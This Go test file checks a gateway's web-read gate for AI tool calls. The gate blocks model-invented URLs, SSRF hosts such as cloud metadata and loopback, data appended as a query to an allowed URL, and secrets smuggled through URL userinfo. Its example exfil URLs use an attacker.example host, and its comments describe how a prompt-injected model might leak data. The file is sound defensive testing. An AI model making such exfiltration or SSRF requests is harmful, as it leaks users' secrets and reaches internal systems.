/*
 * Copyright (c) 2026. TxnLab Inc.
 * All Rights reserved.
 */

package server

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	prototools "github.com/TxnLab/zerosignal/go/tools"
	"github.com/TxnLab/zs-node/internal/tools"
)

func TestNormalizeGateURL(t *testing.T) {
	cases := []struct {
		name   string
		in     string
		want   string
		wantOK bool
	}{
		{"basic", "https://example.com/a", "https://example.com/a", true},
		{"scheme+host lowercased", "HTTPS://Example.COM/A", "https://example.com/A", true},
		{"default https port dropped", "https://example.com:443/a", "https://example.com/a", true},
		{"default http port dropped", "http://example.com:80/a", "http://example.com/a", true},
		{"non-default port kept", "https://example.com:8443/a", "https://example.com:8443/a", true},
		{"trailing slash trimmed", "https://example.com/a/", "https://example.com/a", true},
		{"root trailing slash trimmed", "https://example.com/", "https://example.com", true},
		{"fragment dropped", "https://example.com/a#frag", "https://example.com/a", true},
		{"query kept verbatim", "https://example.com/a?d=secret&x=1", "https://example.com/a?d=secret&x=1", true},
		{"whitespace trimmed", "  https://example.com/a  ", "https://example.com/a", true},
		{"non-http scheme rejected", "ftp://example.com/a", "", false},
		{"no host rejected", "https:///a", "", false},
		{"garbage rejected", "not a url", "", false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, ok := normalizeGateURL(tc.in)
			if ok != tc.wantOK || got != tc.want {
				t.Fatalf("normalizeGateURL(%q) = (%q,%v); want (%q,%v)", tc.in, got, ok, tc.want, tc.wantOK)
			}
		})
	}
}

func TestBlockedGateHost(t *testing.T) {
	blocked := []string{
		"localhost", "sub.localhost", "svc.internal", "printer.local",
		"127.0.0.1", "127.10.20.30", "0.0.0.0",
		"10.0.0.5", "192.168.1.1", "172.16.0.1",
		"169.254.169.254", // cloud metadata
		"::1", "fe80::1", "fc00::1",
		"", // empty host
	}
	for _, h := range blocked {
		if !blockedGateHost(h) {
			t.Errorf("blockedGateHost(%q) = false; want true", h)
		}
	}
	allowed := []string{
		"example.com", "sub.example.com", "8.8.8.8", "1.1.1.1",
		"internalsite.com", // not a *.internal suffix
		"2606:4700:4700::1111",
	}
	for _, h := range allowed {
		if blockedGateHost(h) {
			t.Errorf("blockedGateHost(%q) = true; want false", h)
		}
	}
}

func TestSeedReadableURLs_UserRoleOnly(t *testing.T) {
	// Chat shape: a URL in a user message is seeded; one in an assistant
	// message (a prior-turn output) is NOT — so a prior injection can't
	// pre-authorize a read target.
	body := []byte(`{
		"messages": [
			{"role":"system","content":"be helpful; see https://system.example/x"},
			{"role":"user","content":"please read https://user.example/page, thanks."},
			{"role":"assistant","content":"earlier I mentioned https://assistant.example/y"}
		]
	}`)
	set := seedReadableURLs(body)
	if _, ok := set["https://user.example/page"]; !ok {
		t.Errorf("user-message URL not seeded: %v", set)
	}
	if _, ok := set["https://assistant.example/y"]; ok {
		t.Errorf("assistant-message URL should NOT be seeded: %v", set)
	}
	if _, ok := set["https://system.example/x"]; ok {
		t.Errorf("system-message URL should NOT be seeded: %v", set)
	}
}

func TestSeedReadableURLs_TrailingPunctuationTrimmed(t *testing.T) {
	body := []byte(`{"messages":[{"role":"user","content":"see (https://example.com/a)."}]}`)
	set := seedReadableURLs(body)
	if _, ok := set["https://example.com/a"]; !ok {
		t.Errorf("expected trimmed URL in set, got %v", set)
	}
}

func TestSeedReadableURLs_ChatContentParts(t *testing.T) {
	body := []byte(`{"messages":[{"role":"user","content":[
		{"type":"text","text":"read https://parts.example/a"},
		{"type":"text","text":"and https://parts.example/b"}
	]}]}`)
	set := seedReadableURLs(body)
	for _, want := range []string{"https://parts.example/a", "https://parts.example/b"} {
		if _, ok := set[want]; !ok {
			t.Errorf("expected %q in set, got %v", want, set)
		}
	}
}

func TestSeedReadableURLs_ResponsesInput(t *testing.T) {
	// Bare string input.
	if set := seedReadableURLs([]byte(`{"input":"go read https://resp.example/a"}`)); func() bool {
		_, ok := set["https://resp.example/a"]
		return !ok
	}() {
		t.Errorf("responses string input URL not seeded")
	}
	// Array-of-items input: user item seeded, assistant item excluded.
	body := []byte(`{"input":[
		{"role":"user","content":[{"type":"input_text","text":"read https://resp.example/user"}]},
		{"role":"assistant","content":[{"type":"output_text","text":"https://resp.example/assistant"}]}
	]}`)
	set := seedReadableURLs(body)
	if _, ok := set["https://resp.example/user"]; !ok {
		t.Errorf("responses user-item URL not seeded: %v", set)
	}
	if _, ok := set["https://resp.example/assistant"]; ok {
		t.Errorf("responses assistant-item URL should NOT be seeded: %v", set)
	}
}

func rcWithSeed(body []byte) *requestContext {
	return &requestContext{readableURLs: seedReadableURLs(body), readURLsSeeded: true}
}

func TestWebReadBlockReason_UserProvidedAllowed(t *testing.T) {
	rc := rcWithSeed([]byte(`{"messages":[{"role":"user","content":"read https://user.example/page"}]}`))
	if reason := webReadBlockReason(rc, "https://user.example/page"); reason != "" {
		t.Fatalf("user-provided URL should be allowed, got block: %q", reason)
	}
	// Trailing slash / case variance still matches via normalization.
	if reason := webReadBlockReason(rc, "https://User.example/page/"); reason != "" {
		t.Fatalf("normalized-equivalent URL should be allowed, got block: %q", reason)
	}
}

func TestWebReadBlockReason_SearchResultAllowed(t *testing.T) {
	// No user URLs; a prior search's citation URL is folded in — mirrors
	// what executeBuiltinCalls does mid-batch.
	rc := rcWithSeed([]byte(`{"messages":[{"role":"user","content":"find the docs"}]}`))
	addReadableCitationURLs(rc.readableURLs, prototools.ToolEffect{
		Citations: []prototools.CitationEffect{{URL: "https://docs.example/guide"}},
	})
	if reason := webReadBlockReason(rc, "https://docs.example/guide"); reason != "" {
		t.Fatalf("search-result URL should be allowed, got block: %q", reason)
	}
}

func TestWebReadBlockReason_InventedURLBlocked(t *testing.T) {
	rc := rcWithSeed([]byte(`{"messages":[{"role":"user","content":"summarize the news"}]}`))
	if reason := webReadBlockReason(rc, "https://attacker.example/collect"); reason == "" {
		t.Fatal("a URL the model invented (never in prompt or search) should be blocked")
	}
}

func TestWebReadBlockReason_MutatedAllowedURLBlocked(t *testing.T) {
	// The exfil case: attacker.example ranked in search so its bare URL is
	// allowed, but appending a data query makes a DIFFERENT normalized URL
	// that must be refused.
	rc := rcWithSeed([]byte(`{"messages":[{"role":"user","content":"look this up"}]}`))
	addReadableCitationURLs(rc.readableURLs, prototools.ToolEffect{
		Citations: []prototools.CitationEffect{{URL: "https://attacker.example/page"}},
	})
	if reason := webReadBlockReason(rc, "https://attacker.example/page"); reason != "" {
		t.Fatalf("exact result URL should be allowed, got block: %q", reason)
	}
	if reason := webReadBlockReason(rc, "https://attacker.example/page?d=SECRET"); reason == "" {
		t.Fatal("mutated URL with an appended data query must be blocked (exfil channel)")
	}
}

func TestWebReadBlockReason_SSRFHostBlockedEvenIfSeeded(t *testing.T) {
	// The host screen precedes the membership check, so even a URL the user
	// literally pasted is refused when it targets an internal host.
	rc := rcWithSeed([]byte(`{"messages":[{"role":"user","content":"read http://169.254.169.254/latest/meta-data"}]}`))
	if reason := webReadBlockReason(rc, "http://169.254.169.254/latest/meta-data"); reason == "" {
		t.Fatal("internal/SSRF host must be blocked even when present in the allow-set")
	}
	if reason := webReadBlockReason(rc, "http://127.0.0.1:8080/admin"); reason == "" {
		t.Fatal("loopback host must be blocked")
	}
}

func TestWebReadBlockReason_EmbeddedCredentialsBlocked(t *testing.T) {
	// A host is allow-listed (user pasted a bare URL), but the model tries to
	// smuggle data through userinfo. normalizeGateURL drops userinfo, so the
	// membership check alone would pass — the explicit userinfo reject is what
	// closes it. The real tool fetches the raw string (creds included).
	rc := rcWithSeed([]byte(`{"messages":[{"role":"user","content":"read https://allowed.example/page"}]}`))
	if reason := webReadBlockReason(rc, "https://allowed.example/page"); reason != "" {
		t.Fatalf("bare allow-listed URL should pass, got block: %q", reason)
	}
	if reason := webReadBlockReason(rc, "https://SECRETDATA@allowed.example/page"); reason == "" {
		t.Fatal("URL with embedded credentials on an allow-listed host must be blocked")
	}
}

func TestWebReadBlockReason_SchemeAndNilChecks(t *testing.T) {
	rc := rcWithSeed([]byte(`{}`))
	if reason := webReadBlockReason(rc, "ftp://example.com/x"); reason == "" {
		t.Fatal("non-http scheme must be blocked")
	}
	if reason := webReadBlockReason(nil, "https://example.com/x"); reason == "" {
		t.Fatal("nil requestContext must block (no readable URLs)")
	}
	if reason := webReadBlockReason(&requestContext{}, "https://example.com/x"); reason == "" {
		t.Fatal("nil readableURLs must block")
	}
}

// --- End-to-end gate through executeBuiltinCalls -----------------------------

// fakeWebReadTool stands in for the real zs_web_read so the allow/block
// decision can be observed without any network I/O: it records whether (and
// with what URL) it was dispatched.
type fakeWebReadTool struct {
	calls   int
	lastURL string
}

func (f *fakeWebReadTool) Type() prototools.BuiltinToolType { return toolTypeWebRead }
func (f *fakeWebReadTool) Definition() prototools.BuiltinToolDef {
	return prototools.BuiltinToolDef{Type: toolTypeWebRead, Name: toolTypeWebRead}
}
func (f *fakeWebReadTool) Execute(_ context.Context, args json.RawMessage) (string, error) {
	f.calls++
	var a webReadURLArg
	_ = json.Unmarshal(args, &a)
	f.lastURL = a.URL
	return `{"markdown":"ok"}`, nil
}

// fakeWebSearchTool stands in for zs_web_search: it returns one citation URL
// so the search→read chain can be exercised.
type fakeWebSearchTool struct{ citeURL string }

func (f *fakeWebSearchTool) Type() prototools.BuiltinToolType { return toolTypeWebSearch }
func (f *fakeWebSearchTool) Definition() prototools.BuiltinToolDef {
	return prototools.BuiltinToolDef{Type: toolTypeWebSearch, Name: toolTypeWebSearch}
}
func (f *fakeWebSearchTool) Execute(context.Context, json.RawMessage) (string, error) {
	return `{"results":"x"}`, nil
}
func (f *fakeWebSearchTool) ExecuteWithEffects(_ context.Context, _ json.RawMessage, _ int) (string, prototools.ToolEffect, error) {
	return `{"results":"x"}`, prototools.ToolEffect{
		Citations: []prototools.CitationEffect{{URL: f.citeURL}},
	}, nil
}

func newWebGateServer(t *testing.T, wr tools.Tool, ws tools.Tool) *Server {
	t.Helper()
	reg := tools.NewRegistry()
	reg.Register(wr)
	if ws != nil {
		reg.Register(ws)
	}
	return newToolLoopServer(t, &scriptedProvider{}, reg)
}

func readCall(url string) prototools.ToolCall {
	return prototools.ToolCall{ID: "r", Name: toolTypeWebRead, Arguments: `{"url":` + jsonString(url) + `}`}
}
func searchCall() prototools.ToolCall {
	return prototools.ToolCall{ID: "s", Name: toolTypeWebSearch, Arguments: `{"query":"docs"}`}
}
func jsonString(s string) string { b, _ := json.Marshal(s); return string(b) }

func TestExecuteHayaiCalls_WebReadGate_BlocksInventedURL(t *testing.T) {
	wr := &fakeWebReadTool{}
	srv := newWebGateServer(t, wr, nil)
	rc := &requestContext{body: []byte(`{"messages":[{"role":"user","content":"summarize the news"}]}`)}

	results, _, _, _ := srv.executeBuiltinCalls(context.Background(), rc, 0,
		[]prototools.ToolCall{readCall("https://attacker.example/collect?d=SECRET")}, nil, nil)

	if wr.calls != 0 {
		t.Fatalf("web_read was dispatched for an off-list URL (calls=%d) — gate did not block it", wr.calls)
	}
	if !strings.Contains(results[0].Content, "not permitted") {
		t.Fatalf("expected a not-permitted tool error, got %q", results[0].Content)
	}
}

func TestExecuteHayaiCalls_WebReadGate_AllowsUserProvidedURL(t *testing.T) {
	wr := &fakeWebReadTool{}
	srv := newWebGateServer(t, wr, nil)
	rc := &requestContext{body: []byte(`{"messages":[{"role":"user","content":"read https://user.example/page please"}]}`)}

	srv.executeBuiltinCalls(context.Background(), rc, 0,
		[]prototools.ToolCall{readCall("https://user.example/page")}, nil, nil)

	if wr.calls != 1 || wr.lastURL != "https://user.example/page" {
		t.Fatalf("user-provided URL should have been read; calls=%d lastURL=%q", wr.calls, wr.lastURL)
	}
}

func TestExecuteHayaiCalls_WebReadGate_AllowsSearchThenReadSameBatch(t *testing.T) {
	wr := &fakeWebReadTool{}
	ws := &fakeWebSearchTool{citeURL: "https://docs.example/guide"}
	srv := newWebGateServer(t, wr, ws)
	rc := &requestContext{body: []byte(`{"messages":[{"role":"user","content":"find the docs"}]}`)}

	// search (index 0) then read of its result URL (index 1) in one batch:
	// the citation accrued mid-batch must let the read through.
	srv.executeBuiltinCalls(context.Background(), rc, 0,
		[]prototools.ToolCall{searchCall(), readCall("https://docs.example/guide")}, nil, nil)

	if wr.calls != 1 || wr.lastURL != "https://docs.example/guide" {
		t.Fatalf("search-result URL should have been read; calls=%d lastURL=%q", wr.calls, wr.lastURL)
	}
}
